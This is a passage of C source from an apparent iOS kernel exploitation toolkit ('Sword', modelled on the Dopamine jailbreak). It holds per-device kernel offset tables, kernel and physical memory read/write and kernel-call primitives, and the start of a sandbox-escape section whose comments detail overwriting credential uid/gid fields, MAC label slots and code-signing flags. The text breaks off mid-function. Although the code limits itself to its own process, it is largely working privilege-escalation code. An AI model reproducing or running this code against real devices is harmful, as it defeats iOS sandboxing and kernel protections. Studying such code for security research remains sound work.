#define _POSIX_C_SOURCE 200809L

#include "SwordSupport.h"
#include "SwordExports.h"
#include "SwordArm64.h"
#include "SwordOffsets.h"
#include "SwordTranslation.h"
#include "SwordKernel.h"
#include "SwordPTE.h"
#include "SwordPhysRW.h"

#if __APPLE__
#include <mach/machine.h>
#endif
#include <pthread.h>
#include <setjmp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <sys/stat.h>
#if __APPLE__
#include <sys/sysctl.h>
#endif
#include <sys/types.h>
#include <sys/utsname.h>
#include <unistd.h>
#include <errno.h>
#include <sys/socket.h>

struct kernel_primitives gPrimitives = {0};
sword_system_info_t gSystemInfo = {0};

static int g_offsets_ready = 0;
static int g_target_is_arm64e = -1; // -1 until hw.cpusubtype is known
static int g_target_profile_iphone10_5_16_7_16 = 0;
static char g_offsets_description[256] = "offsets not initialized";
static int g_offsets_from_cache = 0;

static int version_at_least(unsigned major, unsigned minor, unsigned patch,
                            unsigned want_major, unsigned want_minor,
                            unsigned want_patch)
{
    if (major != want_major) return major > want_major;
    if (minor != want_minor) return minor > want_minor;
    return patch >= want_patch;
}

static jmp_buf g_abort_jmp;
static pthread_t g_abort_thread;
static volatile int g_abort_jmp_active = 0;

int sword_call_protected(sword_exploit_init_fn fn, const char *flavor)
{
    if (!fn) {
        return -1;
    }
    g_abort_thread = pthread_self();
    if (setjmp(g_abort_jmp) != 0) {
        g_abort_jmp_active = 0;
        return -1000;
    }
    g_abort_jmp_active = 1;
    int result = fn(flavor);
    g_abort_jmp_active = 0;
    return result;
}

int sword_post_run_protected(int action, char *report, size_t report_size)
{
    int (*fn)(char *, size_t) = NULL;
    switch (action) {
        case SWORD_POST_ACTION_INSPECT:
            fn = sword_post_inspect_self;
            break;
        case SWORD_POST_ACTION_UNSANDBOX:
            fn = sword_post_unsandbox_self;
            break;
        case SWORD_POST_ACTION_RESTORE:
            fn = sword_post_restore_self;
            break;
        case SWORD_POST_ACTION_VERIFY:
            fn = sword_post_verify_self;
            break;
        case SWORD_POST_ACTION_MAP:
            fn = sword_post_map_self;
            break;
        case SWORD_POST_ACTION_DIAG:
            fn = sword_post_diagnose_self;
            break;
        case SWORD_POST_ACTION_MACFLAG:
            fn = sword_post_mac_flag_test_self;
            break;
        case SWORD_POST_ACTION_SLOT0:
            fn = sword_post_label_slot0_self;
            break;
        default:
            return -1;
    }

    g_abort_thread = pthread_self();
    if (setjmp(g_abort_jmp) != 0) {
        g_abort_jmp_active = 0;
        if (report && report_size > 0) {
            size_t used = strnlen(report, report_size - 1);
            snprintf(report + used, report_size - used,
                     "\n[!] KRW transport aborted this post-KRW action. "
                     "The app is still running; no success is claimed.\n");
        }
        return -1000;
    }
    g_abort_jmp_active = 1;
    int result = fn(report, report_size);
    g_abort_jmp_active = 0;
    return result;
}

void sword_abort(int code)
{
    fflush(stdout);
    fflush(stderr);
    if (g_abort_jmp_active && pthread_equal(pthread_self(), g_abort_thread)) {
        longjmp(g_abort_jmp, code == 0 ? 1 : code);
    }
    _exit(code);
}

// CPU family values, matching Dopamine's machine_info.h (also the values the
// iOS kernels report through hw.cpufamily).
#if __APPLE__
#define SWORD_CPUFAMILY_ARM_MONSOON_MISTRAL    0xe81e7ef6u
#define SWORD_CPUFAMILY_ARM_LIGHTNING_THUNDER  0x462504d2u
#define SWORD_CPUFAMILY_ARM_FIRESTORM_ICESTORM 0x1b588bb3u
#define SWORD_CPUFAMILY_ARM_BLIZZARD_AVALANCHE 0xda33d83du
#define SWORD_CPUFAMILY_ARM_EVEREST_SAWTOOTH   0x8765edeau
#define SWORD_CPUFAMILY_ARM_COLL               0x2876f5b5u
#define SWORD_CPUFAMILY_ARM_TUPAI              0x539e0c93u
#define SWORD_CPUFAMILY_ARM_TAHITI             0x6b6f6b30u
#define SWORD_CPUFAMILY_ARM_IBIZA              0x4a91b1e3u
#define SWORD_CPUFAMILY_ARM_DONAN              0x92fb37c9u
#endif

static void set_default_offsets(unsigned major, unsigned minor, unsigned patch,
                                int is_arm64e)
{
    // Full Dopamine jbinfo_initialize_hardcoded_offsets() table, applied with
    // the same version/chip gates Dopamine uses.
    sword_offset_defaults_ctx_t ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.is_arm64e = is_arm64e;
    ctx.darwin_major = major;
    ctx.darwin_minor = minor;
    ctx.darwin_patch = patch;
    ctx.kernel_el = (uint32_t)gSystemInfo.kernelConstant.kernel_el;
    ctx.proc_struct_size = (uint32_t)gSystemInfo.kernelStruct.proc.struct_size;

#if __APPLE__
    uint32_t cpu_family = 0;
    size_t cpu_family_len = sizeof(cpu_family);
    if (sysctlbyname("hw.cpufamily", &cpu_family, &cpu_family_len, NULL, 0)
        == 0) {
        ctx.has_jitbox =
            cpu_family == SWORD_CPUFAMILY_ARM_BLIZZARD_AVALANCHE ||
            cpu_family == SWORD_CPUFAMILY_ARM_EVEREST_SAWTOOTH ||
            cpu_family == SWORD_CPUFAMILY_ARM_COLL ||
            cpu_family == SWORD_CPUFAMILY_ARM_TUPAI ||
            cpu_family == SWORD_CPUFAMILY_ARM_TAHITI ||
            cpu_family == SWORD_CPUFAMILY_ARM_IBIZA ||
            cpu_family == SWORD_CPUFAMILY_ARM_DONAN;
        ctx.is_a11 = cpu_family == SWORD_CPUFAMILY_ARM_MONSOON_MISTRAL;
        ctx.is_a13_a14 =
            cpu_family == SWORD_CPUFAMILY_ARM_LIGHTNING_THUNDER ||
            cpu_family == SWORD_CPUFAMILY_ARM_FIRESTORM_ICESTORM;
    }
#endif
    // Best effort: before the kernel image is parsed this resolves to 0 and
    // the table takes the non-SPTM branches. When the boot constants are
    // initialized from live symbols (see sword_init_boot_constants), SPTM
    // kernels get their SPTM/TXM fields applied.
    ctx.has_sptm = sword_ksym("SPTMArgs") != 0;

    sword_offsets_set_defaults(&gSystemInfo, &ctx);

    // Both DarkSword's original JS port and Dopamine use this static base on
    // the supported arm64/arm64e kernels. It is logged so it can be checked
    // against a kernelcache before running on an unusual build.
    gSystemInfo.kernelConstant.staticBase = 0xfffffff007004000ULL;
}

int sword_support_init(void)
{
    if (g_offsets_ready) {
        return 0;
    }

    struct utsname name;
    if (uname(&name) != 0) {
        snprintf(g_offsets_description, sizeof(g_offsets_description),
                 "uname failed; cannot select offsets");
        return -1;
    }

    unsigned major = 0, minor = 0, patch = 0;
    int parsed = sscanf(name.release, "%u.%u.%u", &major, &minor, &patch);
    if (parsed < 2) {
        snprintf(g_offsets_description, sizeof(g_offsets_description),
                 "unrecognized Darwin release: %s", name.release);
        return -1;
    }

    // Arm64e detection first: the offset table gates on it.
    char osversion[64] = {0};
#if __APPLE__
    cpu_subtype_t cpu_subtype = 0;
    size_t len = sizeof(cpu_subtype);
    if (sysctlbyname("hw.cpusubtype", &cpu_subtype, &len, NULL, 0) == 0) {
        g_target_is_arm64e =
            (cpu_subtype & ~CPU_SUBTYPE_MASK) == CPU_SUBTYPE_ARM64E;
        gSystemInfo.kernelConstant.pointer_mask = g_target_is_arm64e
            ? 0xffffff8000000000ULL : 0;
    } else {
        // Fail closed: the post-KRW writer must not treat an unknown target as
        // non-PPL merely because pointer_mask happens to be zero.
        g_target_is_arm64e = -1;
        gSystemInfo.kernelConstant.pointer_mask = 0;
    }
    size_t osversion_len = sizeof(osversion);
    int have_target_build =
        sysctlbyname("kern.osversion", osversion, &osversion_len, NULL, 0) == 0;
    osversion[sizeof(osversion) - 1] = '\0';
#else
    // Host builds have no Mach target; leave the arm64e decision unknown so
    // no host-side path can mistake an unknown target for a non-PPL one.
    g_target_is_arm64e = -1;
    gSystemInfo.kernelConstant.pointer_mask = 0;
    int have_target_build = 0;
#endif

    set_default_offsets(major, minor, patch, g_target_is_arm64e == 1);

    // Overlay anything a previous successful run discovered for this exact
    // machine / Darwin version / cpu subtype. The first run on an unsupported
    // build uses the table, the live kernel read in the post-KRW phase corrects
    // it, and every later run starts from the corrected values. This is what
    // makes the offset discovery version- and chip-independent instead of
    // tied to one handset.
    {
        sword_offset_env_t cenv;
        memset(&cenv, 0, sizeof(cenv));
        cenv.darwin_major = major;
        cenv.darwin_minor = minor;
        cenv.darwin_patch = patch;
        snprintf(cenv.machine, sizeof(cenv.machine), "%s", name.machine);
        sword_offset_set_t cached;
        memset(&cached, 0, sizeof(cached));
        int cache_hit = 0;
        char why[192] = {0};
        if (sword_offsets_select(&cenv, &cached, why, sizeof(why)) == 0 &&
            sword_offsets_cache_load(&cenv, &cached, &cache_hit, why,
                                     sizeof(why)) == 0 && cache_hit) {
            if (cached.inpcb_list_next && cached.inpcb_list_next < 0x100) {
                gSystemInfo.kernelStruct.inpcb.list_next = cached.inpcb_list_next;
            }
            if (cached.inpcb_list_prev && cached.inpcb_list_prev < 0x100) {
                gSystemInfo.kernelStruct.inpcb.list_prev = cached.inpcb_list_prev;
            }
            if (cached.inpcb_pcbinfo && cached.inpcb_pcbinfo < 0x100) {
                gSystemInfo.kernelStruct.inpcb.pcbinfo = cached.inpcb_pcbinfo;
            }
            if (cached.inpcb_socket && cached.inpcb_socket < 0x100) {
                gSystemInfo.kernelStruct.inpcb.socket = cached.inpcb_socket;
            }
            if (cached.inpcb_icmp6filt >= 0x100 && cached.inpcb_icmp6filt < 0x200) {
                gSystemInfo.kernelStruct.inpcb.icmp6filt = cached.inpcb_icmp6filt;
            }
            if (cached.inpcbinfo_ipi_zone && cached.inpcbinfo_ipi_zone < 0x200) {
                gSystemInfo.kernelStruct.inpcbinfo.ipi_zone =
                    cached.inpcbinfo_ipi_zone;
            }
            if (cached.kalloc_type_view_kt_zv_zv_name &&
                cached.kalloc_type_view_kt_zv_zv_name < 0x100) {
                gSystemInfo.kernelStruct.kalloc_type_view.kt_zv_zv_name =
                    cached.kalloc_type_view_kt_zv_zv_name;
            }
            if (cached.socket_proto && cached.socket_proto < 0x100) {
                gSystemInfo.kernelStruct.socket.proto = cached.socket_proto;
            }
            if (cached.socket_usecount >= 0x200 && cached.socket_usecount < 0x300) {
                gSystemInfo.kernelStruct.socket.usecount = cached.socket_usecount;
            }
            if (cached.protosw_input && cached.protosw_input < 0x100) {
                gSystemInfo.kernelStruct.protosw.input = cached.protosw_input;
            }
            g_offsets_from_cache = 1;
        }
    }

    g_target_profile_iphone10_5_16_7_16 =
        g_target_is_arm64e == 0 &&
        strcmp(name.machine, "iPhone10,5") == 0 &&
        major == 22 && minor == 6 && patch == 0 &&
        have_target_build && strcmp(osversion, "20H392") == 0;

    snprintf(g_offsets_description, sizeof(g_offsets_description),
             "Darwin %s (%s %s, %s): inpcb.icmp6filt=%#llx socket.usecount=%#llx "
             "socket.proto=%#llx staticBase=%#llx",
             name.release, name.machine,
             g_target_is_arm64e == 1 ? "arm64e"
                                      : (g_target_is_arm64e == 0 ? "arm64"
                                                                  : "unknown arch"),
             g_offsets_from_cache ? "cached offsets" : "table offsets",
             (unsigned long long)gSystemInfo.kernelStruct.inpcb.icmp6filt,
             (unsigned long long)gSystemInfo.kernelStruct.socket.usecount,
             (unsigned long long)gSystemInfo.kernelStruct.socket.proto,
             (unsigned long long)gSystemInfo.kernelConstant.staticBase);

    fprintf(stderr, "[sword] %s\n", g_offsets_description);
    g_offsets_ready = 1;
    return 0;
}

int sword_support_darwin_at_least(unsigned major, unsigned minor,
                                  unsigned patch)
{
    // Kernel-layout gate. This deliberately reads kern.osrelease rather than
    // using @available()/__builtin_available(): those ask libSystem for the
    // userland version, which (a) is not what the kernel structures depend on
    // and (b) pulls in the ___isOSVersionAtLeast helper that the pruned iOS SDK
    // releases published by Theos do not export, so the link fails.
    static int cached_major = -1, cached_minor = -1, cached_patch = -1;
    if (cached_major < 0) {
        struct utsname name;
        unsigned m = 0, n = 0, p = 0;
        if (uname(&name) == 0 && sscanf(name.release, "%u.%u.%u", &m, &n, &p) >= 1) {
            cached_major = (int)m;
            cached_minor = (int)n;
            cached_patch = (int)p;
        } else {
            cached_major = 0;
            cached_minor = 0;
            cached_patch = 0;
        }
    }
    return version_at_least((unsigned)cached_major, (unsigned)cached_minor,
                            (unsigned)cached_patch, major, minor, patch);
}

const char *sword_support_offsets_description(void)
{
    return g_offsets_description;
}

/* Defined with the zone map below; needed by the ownership header line. */
static const char *sword_zone_region_of(uint64_t at);

/* Physical <-> virtual translation for the fallback paths (Dopamine
 * primitives.c: kvtophys is vtophys(cpuTTEP, va)). */
static uint64_t sword_kvtophys(uint64_t va)
{
    if (gPrimitives.vtophys) {
        return gPrimitives.vtophys(kconstant(cpuTTEP), va);
    }
    return sword_pte_vtophys(kconstant(cpuTTEP), va);
}

static uint64_t sword_phystokv_fallback(uint64_t pa)
{
    if (gPrimitives.phystokv) {
        return gPrimitives.phystokv(pa);
    }
    return sword_pte_phystokv(pa);
}

/* Split [start, start+size) into kernel-page-aligned chunks (Dopamine
 * enumerate_pages, without blocks). Returns 0 when every chunk was handled,
 * non-zero when the callback requested an early stop. */
static int sword_enumerate_pages(uint64_t start, size_t size,
                                 uint64_t pageSize,
                                 int (*block)(uint64_t curStart, size_t curSize,
                                               void *ctx),
                                 void *ctx)
{
    uint64_t curStart = start;
    size_t sizeLeft = size;
    while (sizeLeft > 0) {
        uint64_t pageOffset = curStart & (pageSize - 1);
        size_t readSize = sizeLeft;
        if (readSize > (size_t)(pageSize - pageOffset)) {
            readSize = (size_t)(pageSize - pageOffset);
        }
        if (!block(curStart, readSize, ctx)) {
            return -1;
        }
        curStart += readSize;
        sizeLeft -= readSize;
    }
    return 0;
}

/* Shared context for the phys-backed chunk iterators (Dopamine _kreadbuf_phys
 * and _kwritebuf_phys). Defined at file scope so the chunk callbacks below can
 * reference it. `base` is the kernel address (kread/kwrite) or physical address
 * (phys read/write); `buffer` is the output or input buffer. */
struct sword_kphys_io {
    uint64_t base;
    void *buffer;
    int pr;
};

static int sword_kreadbuf_phys_chunk(uint64_t curKaddr, size_t curSize, void *ctxp);
static int sword_kwritebuf_phys_chunk(uint64_t curKaddr, size_t curSize, void *ctxp);
static int sword_physreadbuf_virt_chunk(uint64_t curPhys, size_t curSize, void *ctxp);
static int sword_physwritebuf_virt_chunk(uint64_t curPhys, size_t curSize, void *ctxp);

/* Dopamine _kreadbuf_phys: read kernel VAs through the physical backend. */
static int sword_kreadbuf_phys(uint64_t kaddr, void *output, size_t size)
{
    memset(output, 0, size);

    struct sword_kphys_io io = { kaddr, output, 0 };

    sword_enumerate_pages(kaddr, size, sword_pte_real_page_size(),
                          sword_kreadbuf_phys_chunk, &io);
    return io.pr;
}

static int sword_kreadbuf_phys_chunk(uint64_t curKaddr, size_t curSize,
                                     void *ctxp)
{
    struct sword_kphys_io *io = ctxp;
    uint64_t curPhys = sword_kvtophys(curKaddr);
    if (curPhys == 0 && errno != 0) {
        io->pr = errno;
        return 0;
    }
    io->pr = physreadbuf(curPhys, (uint8_t *)io->buffer + (curKaddr - io->base),
                         curSize);
    if (io->pr != 0) {
        return 0;
    }
    return 1;
}

/* Dopamine _kwritebuf_phys. */
static int sword_kwritebuf_phys(uint64_t kaddr, const void *input, size_t size)
{
    struct sword_kphys_io io = { kaddr, (void *)input, 0 };

    sword_enumerate_pages(kaddr, size, sword_pte_real_page_size(),
                          sword_kwritebuf_phys_chunk, &io);
    return io.pr;
}

static int sword_kwritebuf_phys_chunk(uint64_t curKaddr, size_t curSize,
                                      void *ctxp)
{
    struct sword_kphys_io *io = ctxp;
    uint64_t curPhys = sword_kvtophys(curKaddr);
    if (curPhys == 0 && errno != 0) {
        io->pr = errno;
        return 0;
    }
    io->pr = physwritebuf(curPhys,
                          (const uint8_t *)io->buffer + (curKaddr - io->base),
                          curSize);
    if (io->pr != 0) {
        return 0;
    }
    return 1;
}

/* Dopamine _physreadbuf_virt: physical reads through the kernel backend. */
static int sword_physreadbuf_virt(uint64_t physaddr, void *output, size_t size)
{
    memset(output, 0, size);

    struct sword_kphys_io io = { physaddr, output, 0 };

    sword_enumerate_pages(physaddr, size, sword_pte_real_page_size(),
                          sword_physreadbuf_virt_chunk, &io);
    return io.pr;
}

static int sword_physreadbuf_virt_chunk(uint64_t curPhys, size_t curSize,
                                        void *ctxp)
{
    struct sword_kphys_io *io = ctxp;
    uint64_t curKaddr = sword_phystokv_fallback(curPhys);
    if (curKaddr == 0 && errno != 0) {
        io->pr = errno;
        return 0;
    }
    io->pr = kreadbuf(curKaddr,
                      (uint8_t *)io->buffer + (curPhys - io->base),
                      curSize);
    if (io->pr != 0) {
        return 0;
    }
    return 1;
}

/* Dopamine _physwritebuf_virt. */
static int sword_physwritebuf_virt(uint64_t physaddr, const void *input,
                                   size_t size)
{
    struct sword_kphys_io io = { physaddr, (void *)input, 0 };

    sword_enumerate_pages(physaddr, size, sword_pte_real_page_size(),
                          sword_physwritebuf_virt_chunk, &io);
    return io.pr;
}

static int sword_physwritebuf_virt_chunk(uint64_t curPhys, size_t curSize,
                                         void *ctxp)
{
    struct sword_kphys_io *io = ctxp;
    uint64_t curKaddr = sword_phystokv_fallback(curPhys);
    if (curKaddr == 0 && errno != 0) {
        io->pr = errno;
        return 0;
    }
    io->pr = kwritebuf(curKaddr,
                       (const uint8_t *)io->buffer + (curPhys - io->base),
                       curSize);
    if (io->pr != 0) {
        return 0;
    }
    return 1;
}

int physreadbuf(uint64_t physaddr, void *output, size_t size)
{
    if (gPrimitives.physreadbuf) {
        return gPrimitives.physreadbuf(physaddr, output, size);
    }
    else if (gPrimitives.kreadbuf && gPrimitives.phystokv) {
        return sword_physreadbuf_virt(physaddr, output, size);
    }
    return -1;
}

int physwritebuf(uint64_t physaddr, const void *input, size_t size)
{
    if (gPrimitives.physwritebuf) {
        return gPrimitives.physwritebuf(physaddr, input, size);
    }
    else if (gPrimitives.kwritebuf && gPrimitives.phystokv) {
        return sword_physwritebuf_virt(physaddr, input, size);
    }
    return -1;
}

uint64_t physread64(uint64_t pa)
{
    uint64_t value = 0;
    physreadbuf(pa, &value, sizeof(value));
    return value;
}

uint64_t physread_ptr(uint64_t pa)
{
    return UNSIGN_PTR(physread64(pa));
}

uint32_t physread32(uint64_t pa)
{
    uint32_t value = 0;
    physreadbuf(pa, &value, sizeof(value));
    return value;
}

uint16_t physread16(uint64_t pa)
{
    uint16_t value = 0;
    physreadbuf(pa, &value, sizeof(value));
    return value;
}

uint8_t physread8(uint64_t pa)
{
    uint8_t value = 0;
    physreadbuf(pa, &value, sizeof(value));
    return value;
}

int physwrite64(uint64_t pa, uint64_t v)
{
    return physwritebuf(pa, &v, sizeof(v));
}

int physwrite32(uint64_t pa, uint32_t v)
{
    return physwritebuf(pa, &v, sizeof(v));
}

int physwrite16(uint64_t pa, uint16_t v)
{
    return physwritebuf(pa, &v, sizeof(v));
}

int physwrite8(uint64_t pa, uint8_t v)
{
    return physwritebuf(pa, &v, sizeof(v));
}

int kwrite_ptr(uint64_t kaddr, uint64_t pointer, uint16_t salt)
{
    if (sword_host_is_arm64e()) {
        if (!gPrimitives.kexec || !kgadget(pacda)) {
            return -1;
        }
        kwrite64(kaddr, sword_kptr_sign(kaddr, pointer, salt));
    }
    else {
        kwrite64(kaddr, pointer);
    }
    return 0;
}

int kreadbuf(uint64_t kaddr, void *output, size_t size)
{
    if (gPrimitives.kreadbuf) {
        return gPrimitives.kreadbuf(kaddr, output, size);
    }
    else if (gPrimitives.physreadbuf && gPrimitives.vtophys) {
        return sword_kreadbuf_phys(kaddr, output, size);
    }
    return -1;
}

int kwritebuf(uint64_t kaddr, const void *input, size_t size)
{
    if (gPrimitives.kwritebuf) {
        return gPrimitives.kwritebuf(kaddr, input, size);
    }
    else if (gPrimitives.physwritebuf && gPrimitives.vtophys) {
        return sword_kwritebuf_phys(kaddr, input, size);
    }
    return -1;
}

uint64_t kread64(uint64_t va)
{
    uint64_t value = 0;
    kreadbuf(va, &value, sizeof(value));
    return value;
}

uint64_t kread_ptr(uint64_t va)
{
    return UNSIGN_PTR(kread64(va));
}

uint32_t kread32(uint64_t va)
{
    uint32_t value = 0;
    kreadbuf(va, &value, sizeof(value));
    return value;
}

uint16_t kread16(uint64_t va)
{
    uint16_t value = 0;
    kreadbuf(va, &value, sizeof(value));
    return value;
}

uint8_t kread8(uint64_t va)
{
    uint8_t value = 0;
    kreadbuf(va, &value, sizeof(value));
    return value;
}

int kwrite64(uint64_t va, uint64_t v)
{
    return kwritebuf(va, &v, sizeof(v));
}

int kwrite32(uint64_t va, uint32_t v)
{
    return kwritebuf(va, &v, sizeof(v));
}

int kwrite16(uint64_t va, uint16_t v)
{
    return kwritebuf(va, &v, sizeof(v));
}

int kwrite8(uint64_t va, uint8_t v)
{
    return kwritebuf(va, &v, sizeof(v));
}

int kcall(uint64_t *result, uint64_t func, int argc, const uint64_t *argv)
{
    if (!gPrimitives.kcall) {
        return -1;
    }
    if (result) {
        *result = gPrimitives.kcall(func, argc, argv);
    }
    return 0;
}

int sword_physaccess_mapped(uint64_t physaddr, size_t size,
                            void (*fn)(void *ptr))
{
    if (!gPrimitives.physaccess_mapped || !fn) {
        return -1;
    }
    gPrimitives.physaccess_mapped(physaddr, size, fn);
    return 0;
}

int sword_device_supported(char *reason, size_t reason_size)
{
    struct utsname name;
    if (uname(&name) != 0) {
        snprintf(reason, reason_size, "uname failed");
        return 0;
    }

    unsigned darwin_major = 0;
    sscanf(name.release, "%u", &darwin_major);
    if (darwin_major < 22 || darwin_major > 25) {
        snprintf(reason, reason_size,
                 "Darwin %s is outside the tested iOS 16-26 offset table. "
                 "Update the offsets from the exact kernelcache before running.",
                 name.release);
        return 0;
    }

    int model = 0;
    if (sscanf(name.machine, "iPhone%d,", &model) == 1 && model >= 17) {
        snprintf(reason, reason_size,
                 "%s is an iPhone17-or-newer (A18+) target. The native "
                 "DarkSword pe_v2 and ClearSword A18 paths are not implemented "
                 "in these upstream snapshots.", name.machine);
        return 0;
    }
    if (sscanf(name.machine, "iPad%d,", &model) == 1 && model >= 16) {
        snprintf(reason, reason_size,
                 "%s is an iPad16-or-newer (A18+) target. The standalone "
                 "modules have no A18 implementation.", name.machine);
        return 0;
    }
    return 1;
}

uint64_t task_self(void)
{
#if __APPLE__
    // The full Dopamine helper resolves the kernel task address. The only
    // standalone caller is the iOS 15 fallback, whose IPC-port lookup is not
    // implemented here; returning the user Mach port keeps this path inert.
    return (uint64_t)mach_task_self();
#else
    (void)0;
    return 0;
#endif
}

uint64_t sword_task_self_via_port(void)
{
#if __APPLE__
    // mach_task_self() returns the task port name, which on iOS is the
    // kernel address of the ipc_port. The ipc_port's first member is
    // ipc_object, whose first member is the inline kobject; kobject.ko_task
    // sits at +8 (ko_ops at +0, ko_task at +8 on arm64). Walking this needs
    // no kernel symbol, so it works on iOS 16.7 where the symtab is unmapped
    // and ksymbol(allproc) returns 0.
    uint64_t task_port = (uint64_t)mach_task_self();
    fprintf(stderr, "[sword] task_self_via_port: task_port=%#llx\n",
            (unsigned long long)task_port);
    if (!task_port || task_port < 0xffffff0000000000ULL) {
        return 0;
    }
    uint32_t kobj_off = (uint32_t)koffsetof(ipc_port, kobject);
    uint64_t ko = task_port + kobj_off;
    uint64_t task = kread_ptr(ko + 8);
    fprintf(stderr, "[sword] task_self_via_port: kobj_off=%#x ko=%#llx task=%#llx\n",
            kobj_off, (unsigned long long)ko, (unsigned long long)task);
    if (!task) {
        /* Fallback: ipc_object.io_kobject may be at offset 0 if ipc_object
         * is the first member of ipc_port; ko_task still at +8. */
        uint64_t task0 = kread_ptr(task_port + 8);
        fprintf(stderr, "[sword] task_self_via_port: fallback offset0 task=%#llx\n",
                (unsigned long long)task0);
        if (task0) {
            task = task0;
        }
    }
    return task;
#else
    (void)0;
    return 0;
#endif
}

uint64_t task_get_ipc_port_kobject(uint64_t task, uint32_t port)
{
#if __APPLE__
    (void)task;
    (void)port;
    fprintf(stderr, "[sword] task_get_ipc_port_kobject is not available in "
                    "standalone mode (only needed by the iOS 15 fallback)\n");
    return 0;
#else
    (void)task;
    (void)port;
    return 0;
#endif
}
// ---------------------------------------------------------------------------
// Post-KRW privilege elevation (sandbox escape)
//
// This section is the SwordLab equivalent of Dopamine's
// -[DOJailbreaker elevatePrivileges]. It stays self-only: every address it
// writes is derived from the KRW socket this very process created, so it can
// never touch another process's credential.
//
// Three things made the previous version of this file never escape:
//
//  1. so_last_pid was searched for at socket.usecount - 0x20 (0x20c on iOS 16)
//     and, failing that, in the range 0x1e8..0x260. The field actually lives at
//     0x1e4, immediately after so_cred at 0x1e0, so both searches missed it,
//     find_self_ucred() returned -1 and no write was ever attempted. Offsets are
//     now resolved from a version/chip table and validated against the live
//     kernel by Support/SwordOffsets.c instead of being inferred from one
//     unrelated offset.
//
//  2. The socket transport always performs a 32-byte kernel access, even when
//     the caller asks for 8 bytes: early_kreadbuf()/early_kwritebuf() only
//     realign the window when a *page* boundary would be crossed. An 8-byte
//     write therefore read-modify-wrote 32 bytes starting at the requested
//     address, and the upper half landed in the neighbouring zone element,
//     corrupting another object. Confirmed on iPhone10,5 / iOS 16.7.16:
//       zone bound checks: buffer 0xffffffdddd2c9890 of length 32 overflows
//       object 0xffffffdddd2c9810 of size 144 in zone 0xfffffff0251e43c0[cred]
//     which also shows the real geometry: the cred element is 0x90, cr_label at
//     0x78 points at cred+0x80 (an embedded 16-byte mac_label), so slot 1 at
//     label+0x10 = cred+0x90 is outside the credential entirely and belongs to
//     the next zone element. That is why this build writes slot 0. Every access below is clamped to the object
//     that owns it, so a 4- or 8-byte field write never spills.
//
//  3. Writes were gated behind g_ppl_bypass_ready, which nothing ever set. The
//     gate itself was wrong: PPL/SPTM guards page tables, code-signing
//     structures and its own zone metadata, while ucred, proc, proc_ro and the
//     MAC-label zones are ordinary kernel zone memory. That is precisely why
//     Dopamine writes them with plain kwrite32/kwrite64 in elevatePrivileges,
//     before any PPL bypass has been loaded. The gate is now an architecture
//     check plus a readback verification of each individual write.

#include <dirent.h>
#include <stdarg.h>

#include "SwordOffsets.h"

#if defined(__APPLE__)
// Declared here rather than through <sys/proc_info.h> so this file stays
// compilable with the same flags on a non-Apple host.
extern int csops(pid_t pid, unsigned int ops, void *usraddr, size_t usrsz);
#endif

#define CS_OPS_STATUS_local        0
#define CS_PLATFORM_BINARY_local   0x04000000u
#define P_SUGID_local              0x00000100u
// Bits csops(CS_OPS_STATUS) and proc_ro.csflags agree on. Used to identify the
// csflags field by value instead of trusting a table offset.
#define CSFLAGS_COMPARE_MASK       (0x4u | 0x100u | 0x200u | 0x800u | 0x1000u)

// Read at least this much of the credential: cr_label sits at 0x78. The real
// zone element is discovered at runtime (see resolve_label_geometry), never
// assumed, so a kernel that grew the struct cannot make these writes spill.
#define UCRED_SIZE                 0x90  // element size measured live, 4 runs
#define UCRED_MAX_SIZE             0x100
#define UCRED_OFF_UID              0x18
#define UCRED_OFF_RUID             0x1c
#define UCRED_OFF_SVUID            0x20
#define UCRED_OFF_GROUPS           0x28
#define UCRED_OFF_RGID             0x68
#define UCRED_OFF_SVGID            0x6c
#define UCRED_OFF_LABEL            0x78

// Two different label geometries exist across the supported kernels and the
// slot count follows from which one is in use, so nothing here is hardcoded per
// device:
//
//   embedded  cr_label points at a mac_label stored in the tail of the
//             credential itself. Only ml_flags (8) + ml_sle[0] (8) = 0x10 bytes
//             exist, so slot 0 is the only writable slot.
//   separate  cr_label points at its own mac_label_zone element of 0x20 bytes
//             (ml_flags + three slots), which is what Dopamine's arm64e path
//             uses.
//
// Slot i of a label lives at label + (i + 1) * 8 because ml_sle[] starts after
// ml_flags.
#define MAC_LABEL_OBJECT_SIZE      0x20
#define MAC_LABEL_EMBEDDED_SIZE    0x10
// A cr_label this close behind the credential start is the embedded variant.
#define MAC_LABEL_EMBEDDED_LIMIT   0x100

// Upper bounds used to keep a transport window inside the object being walked.
// sizeof(struct socket) is under 0x300 on every supported release, proc is
// ~0x1100 and the proc_ro zone element is 0x80.
#define SOCKET_SCAN_SPAN           0x300
#define PROC_ACCESS_SPAN           0x1000
#define PROC_RO_ACCESS_SPAN        0x80

static void dump_credential_map(uint64_t cred, uint64_t label, char *report,
                                size_t report_size);
static void persist_report(char *report, size_t report_size);
static void dump_element_map(uint64_t base, const char *title, char *report,
                             size_t report_size);

static uint64_t g_krw_socket_kaddr = 0;
static uint64_t g_krw_pcb_kaddr = 0;
static uint64_t g_self_ucred = 0;
static uint64_t g_self_label = 0;
// Geometry of the label pointed to by g_self_label, resolved at runtime.
static uint64_t g_label_owner = 0;      // object a label write must stay inside
static int g_last_label_write_errno = 0;
static size_t g_label_owner_size = 0;   // its size
static size_t g_label_extent = 0;       // label bytes we are allowed to touch
static int g_label_embedded = 0;
// 1 only when the geometry has been *proven* against live memory. While it is 0
// no label byte may be written: both fixed builds still panicked because the
// write was planned from an assumed layout instead of a measured one.
static int g_label_proven = 0;
static int g_socket_is_self = 0;
static int g_krw_socket_published = 0;
static size_t g_cred_obj_span = UCRED_SIZE;  // discovered credential element
static int g_label_slot_used = -1;
static uint64_t g_self_proc = 0;
static uint64_t g_self_proc_ro = 0;
static uint8_t g_ucred_backup[UCRED_MAX_SIZE];
static uint64_t g_label_backup = 0;
static uint32_t g_proc_svuid_backup = 0;
static uint32_t g_proc_svgid_backup = 0;
static int g_proc_svuid_written = 0;
static int g_proc_svgid_written = 0;
static uint32_t g_csflags_backup = 0;
static uint64_t g_csflags_owner = 0;
static uint64_t g_csflags_offset = 0;
static size_t g_csflags_span = 0;
static int g_csflags_backup_valid = 0;
static int g_have_post_backup = 0;
static int g_post_unsandboxed = 0;
static int g_ppl_bypass_ready = 0;

static sword_offset_set_t g_offsets;
static sword_offset_runtime_t g_runtime;
static int g_offsets_resolved = 0;
static int g_offsets_validated = 0;
static char g_offsets_report[1600] = {0};

static void report_append(char *report, size_t report_size, const char *fmt, ...)
{
